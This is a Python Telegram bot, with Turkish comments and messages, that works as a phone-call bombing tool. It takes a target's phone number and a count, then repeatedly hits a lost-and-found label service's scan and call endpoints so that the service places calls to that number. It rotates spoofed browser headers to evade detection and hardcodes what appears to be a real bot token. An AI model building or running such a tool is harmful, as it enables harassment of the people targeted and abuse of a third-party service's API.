import asyncio
import json
import os
import random
import re
from typing import Optional

import aiohttp
from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.types import Message
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties

TOKEN = "9037762039:AAGaRXQpWf0aNelg8s0WH1McHkItD09vp8U"

LABEL = "c3747fba-4ab9-4e25-a774-a495abe3eaf5"
BASE = f"https://api.gozcumobil.com/api/lost-found-labels/{LABEL}"

MAX_CALLS = 20

ADMIN_ID = 9177700672
USERS_FILE = "users.json"

state: dict[int, dict] = {}


# ─── yetki ──────────────────────────────────────────────────────────
def load_users() -> set[int]:
    if not os.path.exists(USERS_FILE):
        return set()
    try:
        with open(USERS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            return set(int(x) for x in data)
    except Exception:
        return set()


def save_users(users: set[int]) -> None:
    with open(USERS_FILE, "w", encoding="utf-8") as f:
        json.dump(sorted(users), f)


def is_allowed(uid: int) -> bool:
    if uid == ADMIN_ID:
        return True
    return uid in load_users()


# ─── header üretici (senin çalışan scriptten) ───────────────────────
PROFILLER = [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{m}.0.0.0 Safari/537.36",
     '"{b}";v="{m}", "{b2}";v="{m}", "Not/A)Brand";v="8"', '"Windows"', "?0", ("Google Chrome", "Chromium")),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{m}.0.0.0 Safari/537.36",
     '"{b}";v="{m}", "{b2}";v="{m}", "Not/A)Brand";v="8"', '"macOS"', "?0", ("Google Chrome", "Chromium")),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{m}.0.0.0 Safari/537.36 Edg/{m}.0.0.0",
     '"{b}";v="{m}", "Chromium";v="{m}", "Not/A)Brand";v="8"', '"Windows"', "?0", ("Microsoft Edge",)),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{ff}) Gecko/20100101 Firefox/{ff}.0", None, '"Windows"', "?0", None),
    ("Mozilla/5.0 (X11; Linux x86_64; rv:{ff}) Gecko/20100101 Firefox/{ff}.0", None, '"Linux"', "?0", None),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{s}.0 Safari/605.1.15", None, '"macOS"', "?0", None),
    ("Mozilla/5.0 (Linux; Android {a}; SM-{mo}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{m}.0.0.0 Mobile Safari/537.36",
     '"{b}";v="{m}", "{b2}";v="{m}", "Not/A)Brand";v="8"', '"Android"', "?1", ("Google Chrome", "Chromium")),
]


def basliklar() -> dict[str, str]:
    ua, ch, plat, mob, mk = random.choice(PROFILLER)
    m = random.randint(119, 135)
    ua = ua.format(
        m=m,
        ff=random.randint(115, 135),
        s=random.randint(15, 18),
        a=random.choice(["13", "14", "15"]),
        mo=random.choice(["G991B", "S918B", "A546B"]),
    )
    h = {
        "accept": "application/json, text/plain, */*",
        "accept-language": random.choice([
            "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
            "tr-TR,tr;q=0.9,en;q=0.8",
        ]),
        "content-type": "application/json",
        "origin": "https://gozcumobil.com",
        "priority": "u=1, i",
        "referer": "https://gozcumobil.com/",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": ua,
    }
    if ch:
        b, b2 = mk[0], mk[-1]
        h["sec-ch-ua"] = ch.format(b=b, b2=b2, m=m)
        h["sec-ch-ua-mobile"] = mob
        h["sec-ch-ua-platform"] = plat
        h["sec-ch-ua-arch"] = random.choice(['"x86"', '"arm"'])
        h["sec-ch-ua-bitness"] = '"64"'
        h["sec-ch-ua-model"] = '""'
        h["sec-ch-ua-platform-version"] = (
            '"10.0.0"' if plat == '"Windows"' else
            '"14.0.0"' if plat == '"Android"' else
            '"14.6.1"'
        )
    return h


def normalize_phone(raw: str) -> Optional[str]:
    d = re.sub(r"\D", "", raw)
    if len(d) == 12 and d.startswith("90"):
        return "+" + d
    if len(d) == 11 and d.startswith("0"):
        return "+90" + d[1:]
    if len(d) == 10 and d.startswith("5"):
        return "+90" + d
    return None


async def istek(session: aiohttp.ClientSession, url: str, headers: dict[str, str],
                body: Optional[str] = None) -> tuple[int, str, str]:
    try:
        async with session.request(
            "POST" if body is not None else "GET",
            url,
            headers=headers,
            data=body.encode() if body is not None else None,
            timeout=aiohttp.ClientTimeout(total=15),
            allow_redirects=False,
        ) as resp:
            text = await resp.text()
            return resp.status, text, ""
    except Exception as e:
        return 0, "", str(e)


async def call_chain(phone: str, adet: int) -> dict:
    ok = 0
    fail = 0
    log: list[str] = []

    async with aiohttp.ClientSession() as session:
        for _ in range(adet):
            c1, b1, _ = await istek(session, BASE + "/scan/", basliklar())
            if c1 != 200:
                fail += 1
                log.append(f"scan fail [{c1}]")
                if c1 == 429:
                    await asyncio.sleep(3)
                continue

            try:
                j = json.loads(b1)
            except Exception:
                j = {}
            ev = j.get("scan_event_id")
            if not ev:
                fail += 1
                log.append("no scan_event_id")
                continue

            payload = json.dumps({"scan_event_id": ev, "caller_phone": phone})
            c2, b2, _ = await istek(session, BASE + "/call/", basliklar(), payload)
            if c2 in (200, 201, 202):
                ok += 1
                log.append(f"ok [{c2}]")
            else:
                fail += 1
                log.append(f"call fail [{c2}]")

            await asyncio.sleep(random.uniform(0.3, 1.2))

    return {"ok": True, "phone": phone, "sent": ok, "fail": fail, "log": log}


# ─── bot ────────────────────────────────────────────────────────────
dp = Dispatcher()


@dp.message(Command("call"))
async def cmd_call(m: Message):
    if not is_allowed(m.from_user.id):
        await m.answer("yetkin yok yarram")
        return
    state[m.chat.id] = {"stage": "phone", "phone": None}
    await m.answer("Numara gir baba")


@dp.message(Command("cancel"))
async def cmd_cancel(m: Message):
    state.pop(m.chat.id, None)
    await m.answer("iptal edildi.")


@dp.message(Command("userekle"))
async def cmd_userekle(m: Message):
    if m.from_user.id != ADMIN_ID:
        await m.answer("yetkin yok yarram")
        return

    parts = m.text.split()
    if len(parts) < 2:
        await m.answer("kullanım: /userekle <id>")
        return

    try:
        uid = int(parts[1])
    except ValueError:
        await m.answer("id sayı olmalı")
        return

    if uid == ADMIN_ID:
        await m.answer("admin zaten yetkili")
        return

    users = load_users()
    if uid in users:
        await m.answer(f"{uid} zaten ekli")
        return

    users.add(uid)
    save_users(users)
    await m.answer(f"✓ {uid} eklendi")


@dp.message(Command("usersil"))
async def cmd_usersil(m: Message):
    if m.from_user.id != ADMIN_ID:
        await m.answer("yetkin yok yarram")
        return

    parts = m.text.split()
    if len(parts) < 2:
        await m.answer("kullanım: /usersil <id>")
        return

    try:
        uid = int(parts[1])
    except ValueError:
        await m.answer("id sayı olmalı")
        return

    users = load_users()
    if uid not in users:
        await m.answer(f"{uid} listede yok")
        return

    users.discard(uid)
    save_users(users)
    await m.answer(f"✓ {uid} silindi")


@dp.message(Command("users"))
async def cmd_users(m: Message):
    if m.from_user.id != ADMIN_ID:
        await m.answer("yetkin yok yarram")
        return

    users = sorted(load_users())
    if not users:
        await m.answer("kayıtlı kullanıcı yok")
        return

    lines = [f"admin: {ADMIN_ID}"] + [str(u) for u in users]
    await m.answer("yetkili id'ler:\n" + "\n".join(lines))


@dp.message(F.text)
async def on_text(m: Message):
    uid = m.from_user.id

    if not is_allowed(uid):
        await m.answer("yetkin yok yarram")
        return

    st = state.get(m.chat.id)
    if not st:
        return

    if st["stage"] == "phone":
        phone = normalize_phone(m.text.strip())
        if not phone:
            await m.answer("numara anlaşılamadı. 5XX XXX XX XX gibi gir.")
            return
        st["phone"] = phone
        st["stage"] = "count"
        await m.answer("Atış sayısı nedir sadıç;")
        return

    if st["stage"] == "count":
        try:
            adet = int(m.text.strip())
        except ValueError:
            await m.answer("sayı gir.")
            return
        if adet < 1 or adet > MAX_CALLS:
            await m.answer(f"1 ile {MAX_CALLS} arası bi sayı gir.")
            return

        phone = st["phone"]
        state.pop(m.chat.id, None)

        await m.answer("Saplama başladı hedef sikiliyor. hayırlı vuruşlar.")
        result = await call_chain(phone, adet)

        summary = f"✓ {result['sent']} sokuş kuyruğa alındı"
        if result["fail"]:
            summary += f" · {result['fail']} hata"
        tail = "\n".join(f"#{i+1:02d} {l}" for i, l in enumerate(result["log"][:15]))
        if tail:
            summary += "\n\n" + tail
        await m.answer(summary)


async def main():
    bot = Bot(TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
